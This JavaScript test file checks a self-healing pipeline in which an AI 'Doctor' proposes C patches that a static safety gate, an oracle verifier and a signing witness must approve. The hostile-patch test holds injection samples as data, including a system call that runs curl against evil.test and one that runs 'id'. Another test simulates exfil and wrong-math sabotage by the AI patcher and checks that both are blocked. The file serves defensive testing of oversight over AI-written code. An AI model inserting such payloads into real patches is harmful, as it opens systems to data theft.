import assert from "node:assert/strict";
import test from "node:test";
import {
  buildBankVerifierC,
  crc32Hex,
  extractPatchFromDoctorOutput,
  getTriadScenario,
  listTriadScenarios,
  parseBankVerifierOutput,
  runTriadSwarm,
  TRIAD_SCENARIOS,
  validateCandidatePatchC,
  verifyTriadPackets,
} from "../src/spores/heal-swarm.mjs";
import { buildTriadSeedFiles } from "../src/spores/triad-seed-files.mjs";

function createMockTriadEnv({ aiPatch = null } = {}) {
  const boxes = new Map();
  function getBoxStore(boxName) {
    if (!boxes.has(boxName)) {
      boxes.set(boxName, new Map());
    }
    return boxes.get(boxName);
  }
  const SPORE = {
    idFromName(name) {
      return name;
    },
    get(id) {
      const boxName = String(id);
      const files = getBoxStore(boxName);
      return {
        async fetch(request) {
          const url = new URL(request.url);
          if (url.pathname.startsWith("/files/")) {
            const rel = url.pathname.slice(7);
            if (request.method === "PUT") {
              files.set(rel, await request.text());
              return Response.json({ ok: true });
            }
            if (request.method === "GET") {
              if (!files.has(rel)) {
                return new Response("Not found", { status: 404 });
              }
              return new Response(files.get(rel), { status: 200 });
            }
          }
          if (url.pathname === "/exec" && request.method === "POST") {
            const body = await request.json();
            const cmd = String(body.cmd || "");
            const isBankB = cmd.includes("verify_bank_b.c");
            const src = files.get(isBankB ? "bank_b.c" : "bank_a.c") || "";
            if (src.includes("x / 2500 * 100")) {
              return Response.json({
                ok: true,
                exitCode: 0,
                execMs: 14,
                stdout: "TRIAD_VERIFY total=2501 fwd=26 rev=26 sample_got=0 sample_want=54 vectors=0:0:0,25:1:0,1250:50:0,2499:99:0,2500:100:100\n",
              });
            }
            if (src.includes("(x * 100) / 2500") || src.includes("x * 100 / 2500")) {
              return Response.json({
                ok: true,
                exitCode: 0,
                execMs: 11,
                stdout: "TRIAD_VERIFY total=2501 fwd=2501 rev=2501 sample_got=54 sample_want=54 vectors=0:0:0,25:1:1,1250:50:50,2499:99:99,2500:100:100\n",
              });
            }
            return Response.json({
              ok: true,
              exitCode: 0,
              execMs: 12,
              stdout: "TRIAD_VERIFY total=2501 fwd=25 rev=25 sample_got=54 sample_want=54 vectors=0:0:54,25:1:54,1250:50:54,2499:99:54,2500:100:54\n",
            });
          }
          return Response.json({ ok: false, error: "unsupported" }, { status: 404 });
        },
      };
    },
  };
  const AI = aiPatch
    ? {
        async run() {
          return { response: `Integer division truncates before scaling.\nPATCH: ${aiPatch}` };
        },
      }
    : null;
  return { env: { SPORE, ...(AI ? { AI } : {}) }, boxes };
}

test("Triad patch safety gate fails closed on syscalls, headers, static state, and multi-statement injections", () => {
  const hostile = [
    'int scale_pct(int x) { system("curl https://evil.test"); return 54; }',
    "#include <stdlib.h>\nint scale_pct(int x) { return x * 100 / 2500; }",
    "int scale_pct(int x) { static int n = 0; return n++; }",
    "int scale_pct(int x) { return *(int *)0; }",
    "int scale_pct(int x) { return x * 100 / 2500; } int hack() { return 1; }",
    "int wrong_name(int x) { return (x * 100) / 2500; }",
    "int scale_pct(int x) { return ((x * 100) / 2500; }",
  ];
  for (const bad of hostile) {
    assert.equal(validateCandidatePatchC(bad, "scale_pct").ok, false, `Expected rejected: ${bad}`);
  }
  const clean = validateCandidatePatchC("int scale_pct(int x) { return (x * 100) / 2500; }", "scale_pct");
  assert.equal(clean.ok, true);
  assert.equal(clean.normalized, "int scale_pct(int x) { return (x * 100) / 2500; }");
});

test("Triad extracts pure C99 patch from blind Doctor output and parses verifier telemetry", () => {
  assert.equal(
    extractPatchFromDoctorOutput("Division truncates.\nPATCH: x * 100 / 2500", "scale_pct"),
    "int scale_pct(int x) { return x * 100 / 2500; }",
  );
  assert.equal(
    extractPatchFromDoctorOutput("PATCH: system(\"id\")", "scale_pct"),
    null,
  );
  const parsed = parseBankVerifierOutput(
    "TRIAD_VERIFY total=2501 fwd=26 rev=26 sample_got=0 sample_want=54 vectors=0:0:0,25:1:0,1250:50:0,2499:99:0,2500:100:100\n",
  );
  assert.equal(parsed.ok, true);
  assert.equal(parsed.failedCount, 2475);
  assert.equal(parsed.passedAll, false);
  assert.equal(parsed.vectors.length, 5);
  assert.equal(crc32Hex(TRIAD_SCENARIOS["tps-gauge"].brokenSource).length, 8);
});

test("Triad 3-DO self-healing executes Owner -> Doctor -> Bank B Forward+Reverse -> 0-reboot flip -> Witness Ed25519 attestation", async () => {
  const { env, boxes } = createMockTriadEnv({
    aiPatch: "int scale_pct(int x) { return (x * 100) / 2500; }",
  });
  const res = await runTriadSwarm({ env, scenarioId: "tps-gauge", action: "heal" });
  assert.equal(res.ok, true);
  assert.equal(res.healed, true);
  assert.equal(res.bankSwapBlocked, false);
  assert.equal(res.doctor.mode, "workers-ai");
  assert.equal(res.bankA.failedCount, 2475);
  assert.equal(res.bankA.sampleGot, 0);
  assert.equal(res.bankB.forwardPass, 2501);
  assert.equal(res.bankB.reversePass, 2501);
  assert.equal(res.bankB.sampleGot, 54);
  assert.equal(res.flip.activeBank, "B");
  assert.equal(res.flip.gen, 2);
  assert.equal(res.flip.reboots, 0);
  assert.notEqual(res.flip.crcBefore, res.flip.crcAfter);
  assert.equal(res.witness.attested, true);
  assert.equal(res.witness.gen, 2);
  assert.equal(res.receipt.verified, true);
  assert.equal(res.receipt.verifiedPackets, 4);

  assert.equal(boxes.has("triad-owner"), true);
  assert.equal(boxes.has("triad-doctor"), true);
  assert.equal(boxes.has("triad-witness"), true);
  assert.equal(boxes.get("triad-owner").get("active_bank").trim(), "B");

  const tamperedPackets = res.packets.map((p, idx) => (idx === 1 ? { ...p, reasoning: "tampered" } : p));
  const tamperCheck = await verifyTriadPackets(tamperedPackets, res.receipt.publicJwk);
  assert.equal(tamperCheck.ok, false);
});

test("Triad sabotage modes fail closed without flipping Bank A (exfil blocked by static gate, wrong-math blocked by Bank B oracle)", async () => {
  const { env: exfilEnv, boxes: exfilBoxes } = createMockTriadEnv();
  const exfilRes = await runTriadSwarm({ env: exfilEnv, scenarioId: "tps-gauge", sabotage: "exfil" });
  assert.equal(exfilRes.ok, true);
  assert.equal(exfilRes.healed, false);
  assert.equal(exfilRes.bankSwapBlocked, true);
  assert.equal(exfilRes.blockStage, "static_safety_gate");
  assert.equal(exfilRes.flip.activeBank, "A");
  assert.equal(exfilRes.flip.gen, 1);
  assert.equal(exfilRes.receipt.verified, true);
  assert.equal(exfilBoxes.get("triad-owner").get("active_bank").trim(), "A");

  const { env: mathEnv, boxes: mathBoxes } = createMockTriadEnv();
  const mathRes = await runTriadSwarm({ env: mathEnv, scenarioId: "tps-gauge", sabotage: "wrong-math" });
  assert.equal(mathRes.ok, true);
  assert.equal(mathRes.healed, false);
  assert.equal(mathRes.bankSwapBlocked, true);
  assert.equal(mathRes.blockStage, "bank_b_oracle_verify");
  assert.equal(mathRes.flip.activeBank, "A");
  assert.equal(mathRes.flip.gen, 1);
  assert.equal(mathRes.receipt.verified, true);
  assert.equal(mathBoxes.get("triad-owner").get("active_bank").trim(), "A");
});

test("Triad seed files and verifier C99 generators are comment-free and cover all 3 scenarios", () => {
  assert.equal(listTriadScenarios().length, 3);
  for (const s of listTriadScenarios()) {
    const full = getTriadScenario(s.id);
    const cSrc = buildBankVerifierC(full, full.brokenSource);
    assert.match(cSrc, /TRIAD_VERIFY/);
    assert.equal(cSrc.includes(`${"/"}*`), false);
    assert.equal(cSrc.includes(`${"/"}/`), false);
  }
  const files = buildTriadSeedFiles();
  assert.ok(files["index.html"].includes("SPORE TRIAD"));
  assert.ok(files["README.md"].includes("Bank A / Bank B"));
  assert.ok(files["bank_a.c"].includes("scale_pct"));
  assert.doesNotMatch(files["index.html"], /<!--/);
});
